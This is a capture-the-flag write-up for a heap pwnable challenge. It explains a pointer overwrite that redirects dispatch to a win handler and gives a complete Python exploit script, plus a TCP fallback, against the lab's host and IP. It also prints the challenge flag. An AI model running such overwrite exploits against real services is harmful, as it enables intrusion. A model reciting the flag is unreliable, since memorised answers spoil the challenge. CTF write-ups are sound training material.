# Heap House of Force — Write-up

- **Event:** Black Hat India CTF
- **Category:** Pwnable
- **Difficulty:** Expert (1000 points)
- **Target:** Aether Titan Heap Allocator v3.0 (`l-b8e3fa4cfe934bb6-8080.cb917a97.tb7.in:443`, TLS; plain TCP fallback `212.2.248.41:31236`)
- **Flag:** `BlackHatIndia{heap_house_of_force_a6a40fedd940_411e7133}`

## Challenge

The heap service accepts a payload to update a chunk and then invokes a dispatch function pointer stored in the heap structure. Its banner discloses the address of the privileged handler, `win_dispatch`, at `0x40120f`.

## Vulnerability & exploitation

The payload copy is unbounded relative to the chunk's data area, so it overwrites the adjacent dispatch pointer. The offset from the payload start to that pointer is 32 bytes. Since the binary uses a fixed address for the handler, 32 padding bytes followed by the little-endian address `0x40120f` redirect dispatch to the privileged routine.

This challenge uses a heap overwrite to reach the win handler; it does not require a libc address or a shell.

## Executable exploit

Requires Python 3. The script uses the TLS endpoint published by the lab. If the endpoint has expired, start the challenge lab again and update `HOST` if its generated name changes. The plain TCP fallback is also shown in the challenge console.

Save as `heap_house_of_force.py` and run with `python3 heap_house_of_force.py`:

```python
#!/usr/bin/env python3
import socket
import ssl
import struct

HOST = "l-b8e3fa4cfe934bb6-8080.cb917a97.tb7.in"
PORT = 443
WIN_DISPATCH = 0x40120F


def main() -> None:
    raw = socket.create_connection((HOST, PORT), timeout=8)
    context = ssl.create_default_context()
    with context.wrap_socket(raw, server_hostname=HOST) as sock:
        sock.settimeout(4)

        # The portmux selects the raw allocator protocol when it receives the
        # non-HTTP exploit data. Send it directly instead of waiting for a prompt.
        payload = b"A" * 32 + struct.pack("<Q", WIN_DISPATCH) + b"\n"
        sock.sendall(payload)

        chunks = []
        while True:
            try:
                data = sock.recv(4096)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)

    output = b"".join(chunks).decode("latin-1", errors="replace")
    print(output, end="")
    if "BlackHatIndia{" not in output:
        raise SystemExit("Flag was not present; confirm the lab is running and the host is current")


if __name__ == "__main__":
    main()
```

### Plain TCP alternative

If TLS port 443 is unavailable while the lab is active, change the connection setup in the script to:

```python
sock = socket.create_connection(("212.2.248.41", 31236), timeout=8)
sock.settimeout(4)
sock.sendall(payload)
```

Then use the same receive loop without the TLS wrapper.

## Result

The dispatch table invoked the privileged handler and returned:

```text
[*] Invoking chunk dispatch table...
[+] SOVEREIGN CLEARANCE GRANTED: BlackHatIndia{heap_house_of_force_a6a40fedd940_411e7133}
```
